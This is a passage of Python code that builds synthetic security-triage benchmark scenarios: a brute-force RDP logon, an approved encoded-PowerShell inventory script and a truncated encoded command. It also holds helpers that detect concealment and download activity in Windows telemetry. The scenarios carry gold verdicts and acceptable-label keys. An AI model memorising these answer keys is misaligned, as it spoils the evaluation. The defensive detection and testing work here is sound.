def rf_roots(rfs: dict) -> list:
    return sorted({root for v in rfs.values() for _, root in v})


def p1_facts(evs: list, threshold: int = 10, window=timedelta(minutes=10), success_within=timedelta(minutes=30)) -> dict:
    """P1 keys: (target host, source IP, target account), after record de-duplication. LogonType is never a key."""
    kept, fails, succ = [], {}, []
    for e in sorted(evs, key=lambda x: (ts(x["timestamp"]), x["event_uid"])):
        if any(duplicate_status(e, k) == "duplicate" for k in kept):
            continue
        kept.append(e)
        if e.get("category") == "auth_failure" and (e.get("metadata") or {}).get("SubStatus") in {"0xC000006A", "0xC0000064"}:
            fails.setdefault((e["hostname"], e["source_ip"], e["username"]), []).append(e)
        elif e.get("category") == "auth_success":
            succ.append(e)
    best_key, best = None, []
    for key, fl in fails.items():
        i = 0
        for j in range(len(fl)):
            while ts(fl[j]["timestamp"]) - ts(fl[i]["timestamp"]) > window:
                i += 1
            if j - i + 1 > len(best):
                best_key, best = key, fl[i:j + 1]
    res = {"p1": len(best) >= threshold, "failures_in_window": len(best), "key": best_key,
           "window_span_s": (ts(best[-1]["timestamp"]) - ts(best[0]["timestamp"])).total_seconds() if best else None}
    if res["p1"]:
        last = ts(best[-1]["timestamp"])
        s = [x for x in succ if (x["hostname"], x["source_ip"], x["username"]) == best_key
             and timedelta(0) < ts(x["timestamp"]) - last <= success_within]
        res.update({"p1s": bool(s), "success_uid": s[0]["event_uid"] if s else None,
                    "success_after_last_failure_s": (ts(s[0]["timestamp"]) - last).total_seconds() if s else None,
                    "logon_types_failures": sorted({x["metadata"]["LogonType"] for x in best}),
                    "logon_type_success": s[0]["metadata"]["LogonType"] if s else None})
    return res


def concealment(f) -> list:
    """Encoded command, hidden window, or second-level encoding in decoded text. Never -NoProfile / -NonInteractive /
    -ExecutionPolicy Bypass. All concealment features of one command are one observation."""
    c = []
    if f.encoded_command:
        c.append("encoded_command")
    if f.hidden_window:
        c.append("hidden_window")
    if f.decoded_text and "frombase64string" in f.decoded_text.lower():
        c.append("nested_base64")
    return c


def proxy_attribution(px: dict, evs: list, window=timedelta(seconds=5)):
    """PROV-1.4 (decision 6): a proxy/HTTP record is attributed to a process only if the network-connection records with the same
    source IP, destination IP and destination port within `window` belong to exactly ONE process identity. Zero or several
    candidate processes (shared NAT/IP, concurrent flows) -> None: the record is unattributed and supports no process-level state."""
    cands = [e for e in evs if e.get("category") == "network_connection" and e.get("source_ip") == px.get("source_ip")
             and e.get("dest_ip") == px.get("dest_ip") and e.get("dest_port") == px.get("dest_port")
             and abs(ts(e["timestamp"]) - ts(px["timestamp"])) <= window]
    pis = {process_identity(e, evs) for e in cands}
    return pis.pop() if len(pis) == 1 else None


def activity_states(proc: dict, evs: list, link=timedelta(seconds=60)) -> dict:
    """COMP-1.5 evidence states for a download command. Each needs its own evidence; none implies another (decision 7):
    download requested / attempted, transfer confirmed, file created, content hash recorded (tie checked separately by
    payload_hash_tied), execution instructed / observed, harmful execution confirmed."""
    f = command_features(proc["command_line"])
    pi = process_identity(proc, evs)
    text = (f.decoded_text or proc["command_line"]).lower()
    nets = [e for e in evs if e.get("category") == "network_connection" and process_identity(e, evs) == pi
            and e.get("dest_ip") in f.ips and timedelta(0) <= ts(e["timestamp"]) - ts(proc["timestamp"]) <= link]
    http = [e for e in evs if e.get("category") == "proxy_http" and e.get("dest_ip") in f.ips and proxy_attribution(e, evs) == pi]
    # transfer confirmation comes ONLY from proxy/HTTP records attributed (unambiguously) to this PI; hash, file-create or EDR file
    # records never confirm transfer (so a hash record can never both confirm the transfer and tie its own hash to it)
    ok_http = [e for e in http if 200 <= int(e["metadata"]["status"]) < 300 and int(e["metadata"]["bytes_received"]) > 0]
    files = [e for e in evs if e.get("category") == "file_creation" and process_identity(e, evs) == pi and entailed(e, evs)]
    paths = {str(e["metadata"]["TargetFilename"]).lower() for e in files}
    hashes = [e for e in evs if content_hash_record(e) is not None and content_hash_record(e)["guid"] == (proc.get("metadata") or {}).get("ProcessGuid")]
    exec_obs = [e for e in evs if (e.get("category") == "process_creation" and (base(e.get("process_name")) in {base(p) for p in paths}
                                                                             or any(p in (e.get("command_line") or "").lower() for p in paths)))
                or (e.get("category") == "powershell_scriptblock" and any(p in str(e.get("metadata", {}).get("Path", "")).lower() for p in paths))]
    exec_obs = [e for e in exec_obs if e is not proc]
    unattributed = [e["event_uid"] for e in evs if e.get("category") == "proxy_http" and e.get("dest_ip") in f.ips
                    and proxy_attribution(e, evs) is None]
    return {"download_requested": f.download_cradle,
            "download_attempted": bool(nets or http), "download_attempt_uids": [e["event_uid"] for e in nets + http],
            "transfer_confirmed": bool(ok_http), "transfer_evidence_uids": [e["event_uid"] for e in ok_http],
            "unattributed_proxy_uids": unattributed,
            "file_created": bool(files), "file_written_at_entailed_path_uids": [e["event_uid"] for e in files],
            "content_hash_recorded": bool(hashes), "content_hash_uids": [e["event_uid"] for e in hashes],
            "execution_instructed": any(m in text for m in EXECUTE_MARKERS),
            "execution_observed": bool(exec_obs), "execution_evidence_uids": [e["event_uid"] for e in exec_obs],
            "harmful_execution_confirmed": False,   # needs an indicator attributable to executed content; none in these drafts
            "concealment": concealment(f), "process_identity": pi,
            "connection_to_cradle_host_uids": [e["event_uid"] for e in nets]}


def prov(**kw) -> dict:
    return kw


ITSM = "synthetic_schema: AEGIS change-record schema (not a product format)"

# ================================================================================================ scenarios
S = []

# 1 ---------------------------------------------------------------------------------------- brute force + success
ds = "v7draft01_bruteforce_success"
WS = "DESKTOP-8F3K2LQ"
evs = [ev(ds, i + 1, f"2026-03-14T02:{10 + (i * 10) // 60:02d}:{(i * 10) % 60:02d}Z", event_id=4625, hostname="srv07",
          username="backupadmin", source_ip="203.0.113.88", provider="Microsoft-Windows-Security-Auditing", channel="Security",
          category="auth_failure",
          metadata={"EventRecordID": 880101 + i, "LogonType": 3, "Status": "0xC000006D", "SubStatus": "0xC000006A",
                    "WorkstationName": WS, "AuthenticationPackageName": "NTLM"}) for i in range(12)]
evs.append(ev(ds, 13, "2026-03-14T02:13:40Z", event_id=4624, hostname="srv07", username="backupadmin", source_ip="203.0.113.88",
              provider="Microsoft-Windows-Security-Auditing", channel="Security", category="auth_success",
              metadata={"EventRecordID": 880113, "LogonType": 10, "TargetLogonId": "0x3E7A12", "WorkstationName": WS}))
evs.append(ev(ds, 14, "2026-03-14T02:13:41Z", event_id=4672, hostname="srv07", username="backupadmin",
              provider="Microsoft-Windows-Security-Auditing", channel="Security", category="privilege_assigned",
              metadata={"EventRecordID": 880114, "SubjectLogonId": "0x3E7A12", "PrivilegeList": "SeDebugPrivilege SeBackupPrivilege"}))
U = by_uid(evs)
fails = [e for e in evs if e["category"] == "auth_failure"]
p1 = p1_facts(evs)
assert p1["p1"] and p1["failures_in_window"] == 12 and p1["window_span_s"] == 110
assert p1["key"] == ("srv07", "203.0.113.88", "backupadmin") and is_public("203.0.113.88")
assert p1["p1s"] and p1["success_uid"] == f"{ds}:13" and p1["success_after_last_failure_s"] == 110
assert p1["logon_types_failures"] == [3] and p1["logon_type_success"] == 10
assert U[f"{ds}:14"]["metadata"]["SubjectLogonId"] == U[f"{ds}:13"]["metadata"]["TargetLogonId"]
assert len({raw_record_hash(e) for e in fails}) == 12                                   # distinct records, not re-ingestion
rf1 = red_flags(evs)
assert not rf1
S.append({
    "draft_id": ds, "title": "External password guessing against an RDP-exposed server, then a successful logon of the same account",
    "gold": {"verdict": "malicious", "compromise_assessment": "probable", "triage_priority": "critical"},
    "telemetry_groups": [
        {"group": "G1", "event_uids": [e["event_uid"] for e in fails], "behaviour_instance": "12 distinct authentication attempts (one key)",
         "summary": "12x 4625 (LogonType 3, SubStatus 0xC000006A: wrong password, account exists) for backupadmin from 203.0.113.88, 110 s",
         "expected_labels": ["brute_force_authentication"], "acceptable_labels": ["brute_force_authentication"]},
        {"group": "G2", "event_uids": [f"{ds}:13"], "behaviour_instance": "1 successful logon",
         "summary": "4624 LogonType 10 logon success, same account and source",
         "expected_labels": ["insufficient_information"],
         "acceptable_labels": ["insufficient_information", "normal_user_activity", "unknown_behaviour", "brute_force_authentication"],
         "acceptable_labels_c3_c4": ["insufficient_information", "unknown_behaviour", "brute_force_authentication"],
         "incorrect_labels_note": ("normal_user_activity is acceptable in C1/C2 (success seen alone) but not in C3/C4 (the summary "
                                   "states the failures). brute_force_authentication on G2 is unsupported and carries no weight.")},
        {"group": "G3", "event_uids": [f"{ds}:14"], "behaviour_instance": "privileges of the new logon session",
         "summary": "4672 special privileges assigned to that logon session (same logon id)",
         "expected_labels": ["insufficient_information"],
         "acceptable_labels": ["insufficient_information", "unknown_behaviour", "normal_user_activity"],
         "incorrect_labels_note": "account_privilege_change is wrong: 4672 records the privileges of an admin logon, not a change"}],
    "context_records": [], "context_applicability": [],
    "provenance": {"event_record_identity": "(computer, channel, provider, EventRecordID); 14 distinct identities, 14 distinct raw hashes",
                   "auth_correlation_keys": "target host srv07 + source IP 203.0.113.88 + target account backupadmin",
                   "logon_type_note": ("observed LogonTypes preserved (failures 3 under Network Level Authentication, success 10); "
                                       "LogonType is recorded but never a correlation key (D-18)")},
    "expected_indicators": [
        {"id": "P1", "tier": "M-establishing pattern", "refs": [e["event_uid"] for e in fails], "anchor": "G1 labelled brute_force_authentication",
         "facts": "12 de-duplicated failures, one key, span 110 s (DC: >= 10 within 10 min)"},
        {"id": "P1S", "tier": "M-establishing pattern", "refs": [f"{ds}:13"],
         "facts": "4624 same host + source + account, 110 s after the last failure (DC: <= 30 min)"}],
    "expected_red_flags": rf_view(rf1),
    "activity_states": {"logon_success_after_guessing": True, "post_logon_activity_observed": False},
    "aggregation_path": "AGG-2.4: P1S established (anchor on G1 + deterministic correlation); no context record -> V1 malicious.",
    "compromise_path": "COMP-1.5: outcome element 'logon success after guessing' observed, no follow-on action -> probable.",
    "triage_path": "TRIAGE-2.4 T1 critical: unexplained P1S; compromise probable.",
    "evidence_for": [
        {"claim": "sustained password guessing against one existing account from one public source", "refs": [e["event_uid"] for e in fails],
         "check": "12 failures, span 110 s, SubStatus 0xC000006A, source public (RFC 5737 stand-in)"},
        {"claim": "the guessing source then authenticated successfully as that account", "refs": [f"{ds}:13"],
         "check": "same host + source + account; 110 s after the last failure (02:11:50 -> 02:13:40)"},
        {"claim": "the resulting session is privileged", "refs": [f"{ds}:14"], "check": "SubjectLogonId == TargetLogonId 0x3E7A12"}],
    "evidence_against": [
        {"claim": "no post-logon activity is observed, so the compromise is probable, not confirmed", "refs": [f"{ds}:13", f"{ds}:14"]},
        {"claim": "the owner may have logged on from the same address (e.g. shared NAT) after a misconfigured client failed 12 times",
         "refs": [f"{ds}:13"]}],
    "telemetry_gaps": ["no process-creation telemetry for srv07 after 02:13:40", "no TerminalServices session events (21/24/25)",
                       "no firewall/VPN/NAT records identifying who uses 203.0.113.88", "no confirmation from the account owner"],
    "what_would_change": [
        "post-logon indicator on a process of logon session 0x3E7A12 -> compromise confirmed",
        "owner confirms the logon from a known address -> the success is explained; P1 attempted remains -> malicious, attempted, medium (D-2)",
        "fewer than 10 de-duplicated failures in 10 min -> brute_force U only -> insufficient_evidence",
        "an approved penetration test FULLY covering srv07, this source, account and window -> explained -> not malicious"],
    "alternative_outcomes": {"malicious": "selected", "conflicting": "not reachable: no context record",
                             "insufficient_evidence": "only if G1 receives no supported brute_force_authentication label",
                             "benign": "not reachable: unexplained supported suspicious behaviour"},
    "label_sensitivity": {"verdict_c4_vs_c1": "SENSITIVE", "reachable_verdicts": ["malicious", "insufficient_evidence"],
                          "d0_labels": {"G1": ["brute_force_authentication"], "G2": ["unknown_behaviour"], "G3": ["unknown_behaviour"]},
                          "d0_verdict": "malicious", "d0_equals_gold": True, "c4_can_beat_d0": False},
    "changes_from_v6": ["dataset renamed (v7); events unchanged in content; gold unchanged (manual review row 3a)"],
    "events": evs})

# 2 ---------------------------------------------------------------------------------------- approved ConfigMgr Run Scripts (benign)
ds = "v7draft02_configmgr_approved"
script2 = "Get-CimInstance Win32_Product | Select-Object Name,Version"
cmd2 = "powershell.exe -NoProfile -ExecutionPolicy Bypass -EncodedCommand " + b64ps(script2)
H2 = sha(script2)
NAME2 = "Inventory-InstalledProducts"
ATT2 = "CHG-2291/ATT-1"
DERIVED2 = "aegis_derived: SHA-256 (UTF-8) computed by AEGIS over script_text of this record; NOT a ConfigMgr field"
EXPORT2 = ("assumed: A3 - the change requester exported the script text from the ConfigMgr console and attached it to the change; the "
           f"cited page does not document that approvers can view or export script text ({CM_SCRIPTS})")
NAME_LABEL2 = (f"documented: script name entered when the script is created; multiple scripts may have the same name ({CM_SCRIPTS}). "
               "Used as a label only, never as an identity")
evs = [
    ev(ds, 1, "2026-03-15T16:20:00Z", provider="ITSM", category="change_record",
       metadata={"change_id": "CHG-2291", "status": "approved", "window_start": "2026-03-16T08:00:00Z", "window_end": "2026-03-16T12:00:00Z",
                 "scope_hosts": ["adm05"], "scope_principals": ["NT AUTHORITY\\SYSTEM"], "mechanism": "ConfigMgr Run Scripts",
                 "mechanism_images": ["ccmexec.exe"],
                 "approved_actions": [{"action_type": "script_execution", "configmgr_script_name": NAME2, "approved_content_ref": ATT2,
                                       "content_sha256_derived": H2, "approved_destinations": [], "approved_paths": []}],
                 "description": "ConfigMgr software inventory run",
                 "field_provenance": prov(change_id=ITSM, status=ITSM, window_start=ITSM, window_end=ITSM, scope_hosts=ITSM,
                                          scope_principals=f"documented: Run Scripts executes as the system or computer account ({CM_SCRIPTS})",
                                          mechanism=ITSM,
                                          mechanism_images="assumed: CcmExec.exe as the parent of the script host is not documented (assumption A2)",
                                          approved_actions=(ITSM + "; approved_content_ref is an ITSM attachment reference (the only link to the "
                                                            "approved text); configmgr_script_name is a label only (duplicate names are "
                                                            "permitted); content_sha256_derived is aegis_derived, copied from the "
                                                            "attachment's derived hash"),
                                          description=ITSM)}),
    ev(ds, 2, "2026-03-15T15:02:00Z", provider="ConfigMgr console (Software Library > Scripts)", category="configmgr_script_approval",
       metadata={"script_name": NAME2, "approval_state": "Approved", "author": "CORP\\jdoe", "approver": "CORP\\asmith",
                 "field_provenance": prov(script_name=NAME_LABEL2,
                                          approval_state=f"documented: Approval State column; approval by the script approver role ({CM_SCRIPTS})",
                                          author=f"documented: script author; by default authors cannot approve their own scripts ({CM_SCRIPTS})",
                                          approver=f"documented: script approver role ({CM_SCRIPTS})")}),
    ev(ds, 3, "2026-03-16T09:14:01Z", hostname="adm05", provider="ConfigMgr client Scripts.log", category="agent_activity_log",
       metadata={"activity": "script run recorded",
                 "field_provenance": prov(activity=("assumed: paraphrase of free-text log content. Scripts.log is documented to record "
                                                    "'the activity of when Configuration Manager scripts run on the client' "
                                                    f"({CM_LOGS}); no native fields (e.g. a script identifier or hash) are asserted"))}),
    ev(ds, 4, "2026-03-16T09:14:03Z", event_id=1, hostname="adm05", username="NT AUTHORITY\\SYSTEM", process_name=PS, process_id=7120,
       parent_process=CCM, parent_process_id=2304, command_line=cmd2, provider="Microsoft-Windows-Sysmon",
       channel="Microsoft-Windows-Sysmon/Operational", category="process_creation",
       metadata={"EventRecordID": 551201, "ProcessGuid": "{8d2f0b1a-1c43-65f5-a1b2-000000001c00}",
                 "ParentProcessGuid": "{8d2f0b1a-0f10-65f5-0e00-000000001c00}", "IntegrityLevel": "System"}),
    ev(ds, 5, "2026-03-16T09:14:05Z", event_id=3, hostname="adm05", username="NT AUTHORITY\\SYSTEM", process_name=CCM, process_id=2304,
       source_ip="10.20.4.15", dest_ip="10.20.0.5", dest_port=443, provider="Microsoft-Windows-Sysmon",
       channel="Microsoft-Windows-Sysmon/Operational", category="network_connection",
       metadata={"EventRecordID": 551202, "ProcessGuid": "{8d2f0b1a-0f10-65f5-0e00-000000001c00}", "dest_hostname": "sccm01.corp.example"}),
    ev(ds, 6, "2026-03-16T09:15:10Z", hostname="adm05", provider="ConfigMgr console (Monitoring > Script Status)", category="configmgr_script_status",
       metadata={"client_operation_id": 16777321, "device": "adm05", "script_name": NAME2, "exit_code": 0,
                 "output_format": "JSON",
                 "field_provenance": prov(client_operation_id=f"documented: ClientOperationId column, an integer value ({CM_SCRIPTS})",
                                          device="assumed: target device as shown in Script Status; column name not verified",
                                          script_name=("assumed: script name as shown in Script Status; column name not verified; a "
                                                       "label only (duplicate names are permitted)"),
                                          exit_code=f"documented: script exit code, 0 generally indicates success ({CM_SCRIPTS})",
                                          output_format=f"documented: JSON output via ConvertTo-Json ({CM_SCRIPTS})")}),
    ev(ds, 7, "2026-03-15T16:20:00Z", provider="ITSM attachment", category="approved_script_content",
       metadata={"attachment_id": ATT2, "attached_to_change": "CHG-2291", "configmgr_script_name": NAME2, "script_text": script2,
                 "script_text_sha256_derived": H2,
                 "field_provenance": prov(attachment_id=ITSM, attached_to_change=ITSM,
                                          configmgr_script_name="assumed: name as labelled by the exporter; a label only, never an identity",
                                          script_text=EXPORT2, script_text_sha256_derived=DERIVED2)}),
]
U = by_uid(evs)
f2 = command_features(cmd2)
assert f2.encoded_command and f2.exec_policy_bypass and f2.no_profile and not f2.download_cradle and not f2.hidden_window
assert decode_encoded_command(cmd2) == script2 and concealment(f2) == ["encoded_command"]
assert sha(runtime_content(U[f"{ds}:4"])) == U[f"{ds}:7"]["metadata"]["script_text_sha256_derived"] == H2
rf2 = red_flags(evs)
assert not rf2, "ExecutionPolicy Bypass / NoProfile must not produce a red flag"
cov2, dims2 = change_applicability(U[f"{ds}:1"], U[f"{ds}:4"], approvals=[U[f"{ds}:2"]], statuses=[U[f"{ds}:6"]], contents=[U[f"{ds}:7"]])
assert cov2 == "FULL" and dims2["action"] == "match" and dims2["independent_telemetry"] == "match", (cov2, dims2)
assert dims2["product_approval_corroborating"] == "name_consistent_not_exact" and dims2["same_name_approval_records"] == 1, dims2
assert dims2["operation_record_corroborating"] == "recorded_name_only_not_linkable", dims2
assert not any(is_public(e["dest_ip"]) for e in evs if e.get("dest_ip"))
S.append({
    "draft_id": ds, "title": "Approved ConfigMgr Run Scripts inventory script (encoded PowerShell with ExecutionPolicy Bypass under CcmExec)",
    "gold": {"verdict": "benign", "compromise_assessment": "none_observed", "triage_priority": "low"},
    "gold_conditionality": ("benign rests on FULL coverage and is conditional on scenario assumptions A1, A2 and A3 (none is a "
                            "documented ConfigMgr capability). A1 makes the executed content visible; A2 makes the mechanism match; "
                            "A3 makes the attached export the genuinely approved text. If A1 fails the action dimension is not_observable "
                            "-> PARTIAL; if A3 fails (no genuine export attached) the approved content is missing or untrustworthy -> "
                            "DEFECTIVE; either way the verdict is not benign."),
    "assumptions": {
        "A1": "the Run Scripts launch form exposes the executed script content (here: -EncodedCommand in the Sysmon 1 command line)",
        "A2": "CcmExec.exe is the parent process of the script host",
        "A3": ("the approved script content is genuinely exported (by the change requester) and attached to the change record "
               "CHG-2291 as ATT-1; Microsoft does not document that approvers can view or export script text"),
        "status": "scenario assumptions for a development case; NOT confirmed Microsoft ConfigMgr capabilities",
        "hash_equality_scope": ("equality of the two AEGIS-derived SHA-256 values establishes CONTENT EQUALITY between what ran and "
                                "the attached text. It does not by itself establish that the approval process was authentic, that "
                                "the attachment is what the approver reviewed, or that the ConfigMgr approval refers to that text")},
    "telemetry_groups": [
        {"group": "G1", "event_uids": [f"{ds}:4"], "behaviour_instance": "process start of PowerShell (ProcessGuid ...1c00)",
         "summary": "CcmExec -> powershell -NoProfile -ExecutionPolicy Bypass -EncodedCommand (decodes to Get-CimInstance Win32_Product)",
         "expected_labels": ["obfuscated_command"],
         "acceptable_labels": ["obfuscated_command", "command_interpreter_execution", "sanctioned_admin_activity"],
         "incorrect_labels_note": "ingress_tool_transfer / credential_dumping are unsupported"},
        {"group": "G2", "event_uids": [f"{ds}:5"], "behaviour_instance": "CcmExec's own network flow to the internal site server",
         "summary": "CcmExec -> internal site server 10.20.0.5:443", "expected_labels": ["sanctioned_admin_activity"],
         "acceptable_labels": ["sanctioned_admin_activity", "trusted_signed_software", "normal_user_activity", "unknown_behaviour"]}],
    "context_records": [
        {"record": "X1", "event_uids": [f"{ds}:1"], "kind": "change_record",
         "facts": "approved change; SYSTEM; ccmexec.exe; approved action references attachment CHG-2291/ATT-1 and its derived hash"},
        {"record": "X2", "event_uids": [f"{ds}:2"], "kind": "configmgr_script_approval",
         "facts": "a script NAMED Inventory-InstalledProducts is Approved by a non-author; no content identity"},
        {"record": "X3", "event_uids": [f"{ds}:3"], "kind": "agent_activity_log", "facts": "Scripts.log records a script run on adm05 (no native fields asserted)"},
        {"record": "X4", "event_uids": [f"{ds}:6"], "kind": "configmgr_script_status",
         "facts": "ClientOperationId 16777321, exit code 0; device and name columns assumed; not linkable to the process or content"},
        {"record": "X5", "event_uids": [f"{ds}:7"], "kind": "approved_script_content",
         "facts": "the approved script text attached to CHG-2291 (export mechanism assumed) with its AEGIS-derived SHA-256"}],
    "context_applicability": [{"record": "X1", "applies_to": f"{ds}:4", "result": cov2, "dimensions": dims2,
                               "note": ("exact action identity = AEGIS-derived hash of the runtime-visible executed content (decoded "
                                        "-EncodedCommand, assumption A1) equals the AEGIS-derived hash of the attachment reached through "
                                        "the change record's attachment reference. ConfigMgr approval and status records corroborate by "
                                        "name only and are never used as identity")}],
    "evidence_linkage": {
        "configmgr_approval_metadata": {"record": "X2", "establishes": "a script with this name is Approved by a non-author approver",
                                        "cannot_establish": "which script content was approved: names are not unique and no script identifier or hash is documented"},
        "operation_status": {"record": "X4", "establishes": "a ClientOperationId (integer) and exit code 0 for a script run",
                             "cannot_establish": "a link to process 7120 or to the executed content (device/name columns assumed; names not unique)"},
        "scripts_log_activity": {"record": "X3", "establishes": "the ConfigMgr client recorded script activity on adm05",
                                 "cannot_establish": "anything field-level: the log format is undocumented"},
        "approved_content_export": {"record": "X5", "establishes": "the exact text approved under CHG-2291",
                                    "limitation": "export mechanism is an assumption; it cannot be tied to the ConfigMgr approval except by name"},
        "aegis_derived_hashes": {"approved": H2, "executed": sha(runtime_content(U[f"{ds}:4"])),
                                 "method": "SHA-256 over UTF-8 text, computed by AEGIS; neither is a ConfigMgr field"},
        "runtime_content_evidence": {"event": f"{ds}:4", "source": "Sysmon 1 command line, decoded -EncodedCommand",
                                     "depends_on": "assumption A1 (launch form carries the script text)"},
        "exact_link": "executed-content hash == approved-attachment hash, reached by approved_content_ref (no name used)",
        "gap_if_A1_fails": ("if the client runs the script from a file whose text is not logged, the executed content is not "
                            "observable: action not_observable -> PARTIAL -> no V3a. A PowerShell 4104 script-block record of the "
                            "executed text would restore the exact link (decision R-9: use it in held-out ConfigMgr scenarios)")},
    "source_validation": {
        "documented": ["Scripts.log records when ConfigMgr scripts run on the client", "Run Scripts executes as the system or computer account",
                       "scripts need approval by the script approver role; authors cannot approve their own scripts by default",
                       "Approval State column", "ClientOperationId column (integer)", "exit code 0 generally indicates success",
                       "JSON output", "multiple scripts may have the same name"],
        "not_documented_and_not_asserted": ["any script identifier, GUID, hash or version (in Scripts.log or elsewhere on the cited pages)",
                                            "Scripts.log line format", "that approvers can view or export the script text",
                                            "a link from ClientOperationId to a process or to script content",
                                            "how the client launches PowerShell (command-line form, -EncodedCommand vs a script file)",
                                            "CcmExec.exe as the parent process of the script host"],
        "scenario_assumptions": "see the draft-level 'assumptions' section (A1, A2, A3)",
        "sources": [CM_SCRIPTS, CM_LOGS]},
    "provenance": {"process_identities": {f"{ds}:4": process_identity(U[f"{ds}:4"], evs), f"{ds}:5": process_identity(U[f"{ds}:5"], evs)}},
    "expected_indicators": [{"id": "U-obfuscated_command", "tier": "U", "refs": [f"{ds}:4"],
                             "explained_by": ("X1 FULL: content-linked to the approved attachment X5; behaviour consistent with the exact "
                                              "approved script (case 2 of the conflict definition)")}],
    "expected_red_flags": rf_view(rf2),
    "contextual_features_not_red_flags": {f"{ds}:4": ["exec_policy_bypass", "no_profile"]},
    "activity_states": {"download_requested": False, "execution_observed_of_approved_script": True},
    "aggregation_path": ("AGG-2.4: the supported U (obfuscated_command) is on a FULL-covered root whose executed content equals the approved "
                         "content; no uncovered red flag -> explained; no M; no unexplained indicator; no gap -> V3a benign (covered)."),
    "compromise_path": "COMP-1.5: V3 -> none_observed.",
    "triage_path": "TRIAGE-2.4 T4 low.",
    "evidence_for": [
        {"claim": "the executed script text is the text approved under the change", "refs": [f"{ds}:1", f"{ds}:7", f"{ds}:4"],
         "check": "AEGIS-derived hashes equal; attachment reached by reference, not by name"},
        {"claim": "a script with that name was approved in ConfigMgr by a non-author approver (corroborating, name-level only)",
         "refs": [f"{ds}:2"], "check": "Approved; approver != author; 1 record with that name"},
        {"claim": "ConfigMgr recorded script activity on adm05 and an operation with exit code 0 (corroborating, not linkable)",
         "refs": [f"{ds}:3", f"{ds}:6"], "check": "Scripts.log activity; ClientOperationId integer"},
        {"claim": "host, time, principal and mechanism within the declared scope; telemetry from a different provider agrees",
         "refs": [f"{ds}:1", f"{ds}:4"], "check": "all required dimensions match"}],
    "evidence_against": [
        {"claim": "encoded PowerShell with ExecutionPolicy Bypass is common in attacks; benign here only because the exact action is approved",
         "refs": [f"{ds}:4"]},
        {"claim": "the ConfigMgr approval cannot be tied to the approved text except by name; a same-name script could have been approved instead",
         "refs": [f"{ds}:2", f"{ds}:7"]},
        {"claim": "the exact link depends on assumption A1 (launch form), which is not documented", "refs": [f"{ds}:4"]}],
    "telemetry_gaps": ["PowerShell script-block logging (4104) of the executed text", "ConfigMgr audit of who created/approved the script and when",
                       "the actual Run Scripts launch command line on a real client (not documented; assumption A1)",
                       "any documented script identifier linking the ConfigMgr approval to content"],
    "what_would_change": [
        "executed content not visible (script launched from a file, no 4104) -> action not_observable -> PARTIAL -> V3a unavailable -> "
        "insufficient_evidence unless the V3b observed-complete conditions hold (they need a telemetry inventory, absent here)",
        "executed-content hash differs from the approved attachment -> CONTRADICTED -> RF7 + unexplained U on one root -> insufficient_evidence, high",
        "approval found only by script name (no attachment reference) -> exact link unavailable -> DEFECTIVE -> not benign",
        "no ConfigMgr record of that name Approved by a non-author -> corroboration contradicts -> CONTRADICTED",
        "a second, Denied script with the same name -> no change (name-level corroboration is never exact; the content link decides)",
        "an additional child process or write not consistent with the approved script, with M established on it -> conflicting"],
    "alternative_outcomes": {"benign": "selected (conditional on A1/A2)", "insufficient_evidence": "if any required dimension were undeclared, not observable or mismatched",
                             "conflicting": "not reachable: no harmful activity outside the approved scope", "malicious": "not reachable"},
    "label_sensitivity": {"verdict_c4_vs_c1": "INVARIANT", "reachable_verdicts": ["benign"],
                          "reason": "every supportable malicious-indicative label falls on the FULL-covered root and is consistent with the approval",
                          "d0_labels": {"G1": ["obfuscated_command", "command_interpreter_execution", "sanctioned_admin_activity"], "G2": ["unknown_behaviour"]},
                          "d0_verdict": "benign", "d0_equals_gold": True, "c4_can_beat_d0": False},
    "changes_from_v6": [
        "dataset renamed (v7); events unchanged in content; assumptions A1-A3 unchanged; gold unchanged (manual review row 6a)"],
    "events": evs})

# 3 ---------------------------------------------------------------------------------------- truncated encoded PowerShell
ds = "v7draft03_ps_insufficient"
full = b64ps("$s='" + "A" * 60 + "'; Write-Output $s")
cmd3 = "powershell.exe -NoProfile -EncodedCommand " + full[:57]
AEG = "synthetic_schema: AEGIS collector telemetry-gap record"
evs = [
    ev(ds, 1, "2026-03-18T15:42:10Z", event_id=4688, hostname="ws31", username="CORP\\mlee", process_name=PS, process_id=9012,
       parent_process=r"C:\Windows\explorer.exe", parent_process_id=4410, command_line=cmd3,
       provider="Microsoft-Windows-Security-Auditing", channel="Security", category="process_creation",
       metadata={"EventRecordID": 3310457, "SubjectLogonId": "0x51A2C"}),
    ev(ds, 2, "2026-03-18T15:42:10Z", hostname="ws31", provider="AEGIS-collector", category="telemetry_gap",
       metadata={"missing": ["network", "file", "sysmon", "powershell_scriptblock"], "gap_start": "2026-03-18T00:00:00Z",
                 "gap_end": "2026-03-19T00:00:00Z", "note": "legacy build; only Security 4688 is collected",
                 "field_provenance": prov(missing=AEG, gap_start=AEG, gap_end=AEG, note=AEG)}),
]
f3 = command_features(cmd3)
prefix3 = partial_decode_prefix(cmd3)
assert f3.encoded_command and decode_encoded_command(cmd3) is None and not f3.hidden_window and not f3.download_cradle
assert len(full[:57]) % 4 == 1 and prefix3 == "$s='" + "A" * 17, prefix3
rf3 = red_flags(evs)
assert not rf3
S.append({
    "draft_id": ds, "title": "User-launched encoded PowerShell with a truncated, partially decodable payload and no other telemetry",
    "gold": {"verdict": "insufficient_evidence", "compromise_assessment": "undetermined", "triage_priority": "high"},
    "telemetry_groups": [
        {"group": "G1", "event_uids": [f"{ds}:1"], "behaviour_instance": "process start (4688; identity host+PID+start+image)",
         "summary": "explorer.exe -> powershell -NoProfile -EncodedCommand <truncated; 56-char prefix decodes to $s='AAAA...>",
         "expected_labels": ["obfuscated_command"], "acceptable_labels": ["obfuscated_command", "command_interpreter_execution", "insufficient_information"],
         "incorrect_labels_note": "ingress_tool_transfer and normal_user_activity are unsupported"}],
    "context_records": [{"record": "X1", "event_uids": [f"{ds}:2"], "kind": "telemetry_gap", "facts": "no network, file, Sysmon or script-block telemetry for ws31 that day"}],
    "context_applicability": [],
    "decoding": {"payload_chars": 57, "valid_base64_prefix_chars": 56, "prefix_decoded": prefix3, "status": "PARTIALLY DECODABLE, UNINFORMATIVE PREFIX"},
    "provenance": {"process_identities": {f"{ds}:1": process_identity(evs[0], evs)}},
    "expected_indicators": [{"id": "U-obfuscated_command", "tier": "U", "refs": [f"{ds}:1"], "explained_by": None}],
    "expected_red_flags": rf_view(rf3),
    "activity_states": {"command_fully_decodable": False},
    "aggregation_path": "AGG-2.4: one unexplained U; no independent indicator; telemetry gap -> not benign (V3b needs complete telemetry) -> V4.",
    "compromise_path": "COMP-1.5: V4 -> undetermined.",
